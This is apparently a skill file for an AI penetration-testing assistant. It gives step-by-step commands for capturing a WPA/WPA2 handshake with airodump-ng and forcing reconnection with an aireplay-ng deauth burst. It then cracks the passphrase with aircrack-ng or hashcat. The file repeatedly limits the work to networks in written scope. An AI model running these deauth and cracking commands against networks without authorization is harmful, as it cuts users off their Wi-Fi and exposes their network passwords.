# Wi-Fi Handshake Capture & Crack

> Capture a WPA/WPA2 4-way handshake from an in-scope AP and attempt to recover the passphrase from a wordlist.

## When to use this skill

The target is a Wi-Fi network you have explicit written authorization to test, and the goal is
assessing passphrase strength (weak/guessable PSK). Requires a wireless adapter capable of monitor
mode and packet injection, attached and selected in the Targets/adapter picker.

## Workflow

1. **Identify the adapter and target.**
   - `iw dev` — list wireless interfaces (or use the adapter already selected in Settings).
   - `airmon-ng check kill` — stop processes that interfere with monitor mode.
   - Confirm the target SSID/BSSID is a Target tagged with scope type "Wireless" before doing
     anything else — don't survey-then-guess which network is in scope.
2. **Enable monitor mode.**
   - `airmon-ng start <iface>` — e.g. `airmon-ng start wlan1`, producing `wlan1mon`.
3. **Survey for the target AP.**
   - `airodump-ng` is an ncurses tool — it opens the terminal directly for its live screen, which
     doesn't exist when a command tool runs it non-interactively, so it can hang indefinitely even
     wrapped in `timeout` (confirmed: the exact same command hung with zero output for 50+ seconds
     outside a real terminal, and only returned once one was attached). Never run it as a plain
     foreground call — always background it and read the file it writes, even for a short survey:
     `nohup timeout 20 airodump-ng -w survey <mon-iface> > /dev/null 2>&1 & echo "survey pid $!"`,
     wait (e.g. `sleep 22`), then `cat survey-01.csv` (the CSV is always written alongside the .cap
     when `-w` is given, regardless of what the live screen shows) and clean up with
     `kill <pid> 2>/dev/null`. If 20s shows nothing for the target SSID yet, repeat with a longer
     window rather than assuming it's out of range.
   - Note the BSSID and channel of the authorized target from that CSV — this is the first thing
     worth reporting back to the user (BSSID, channel, encryption, signal strength), not just a
     silent step on the way to cracking.
4. **Start capture on the target channel only, in the background.**
   - Each tool call here runs one command and waits for it to exit, so a capture that needs to
     overlap with a deauth burst has to be backgrounded explicitly, not just run first:
     `nohup airodump-ng -c <channel> --bssid <bssid> -w capture <mon-iface> > /dev/null 2>&1 & echo "capture pid $!"`
   - This returns immediately with the backgrounded process's PID — note it for step 6.
5. **Send a deauth burst while the capture is still running.**
   - `aireplay-ng -0 5 -a <bssid> <mon-iface>` — this runs in the foreground (normally, a few
     seconds) and completes on its own while the backgrounded capture from step 4 keeps listening.
   - Against an authorized AP/clients only — never a BSSID outside the written scope.
6. **Give it a moment, then stop the capture and check the result.**
   - `sleep 15` (lets a reassociation/handshake land after the deauth), then
     `kill <pid-from-step-4>` to stop airodump-ng cleanly.
   - `aircrack-ng -b <bssid> capture-01.cap` — reports "1 handshake" if successful. Always pass
     `-b <bssid>`; without it, a capture with more than one AP in range makes aircrack-ng prompt
     for a selection, which hangs the same way an un-backgrounded ncurses call does. If no
     handshake yet, repeat steps 4-6 with a longer wait before concluding it failed.
7. **Attempt to crack it against a wordlist.**
   - `aircrack-ng -w <wordlist.txt> -b <bssid> capture-01.cap`
   - For GPU-accelerated cracking, convert and use hashcat instead:
     `hcxpcapngtool -o hash.hc22000 capture-01.cap` then
     `hashcat -m 22000 hash.hc22000 <wordlist.txt>`
   - A large wordlist is available at `/mnt/hgfs/wordlists/weakpass_4a.txt` (a VMware shared
     folder into the host, not copied into the VM's own disk) — it is enormous (~82 GB, ~8.4
     billion lines), so start with a small, fast wordlist first (e.g. rockyou.txt, common in
     Kali's `/usr/share/wordlists/`) and only fall back to weakpass_4a.txt if that doesn't crack
     it. Always background a run against it (`nohup aircrack-ng -w /mnt/hgfs/wordlists/weakpass_4a.txt
     -b <bssid> capture-01.cap > crack.log 2>&1 & echo "crack pid $!"`) since it can run for a very
     long time — check progress periodically with `tail crack.log` rather than waiting on it
     synchronously, and tell the user realistically how long a full pass could take rather than
     implying it will finish quickly.
8. **Record the result** (cracked or not, time taken, wordlist used) in the Target's notes for the
   client report.

## Notes

- Deauth/injection only against BSSIDs and clients within the written scope.
- If the AP uses WPA3/SAE, this handshake-based approach does not apply — note that instead of
  forcing it.
- This file is user-editable: adjust channel-lock behavior, add a default wordlist path, or change
  the cracking tool preference to fit your usual kit.
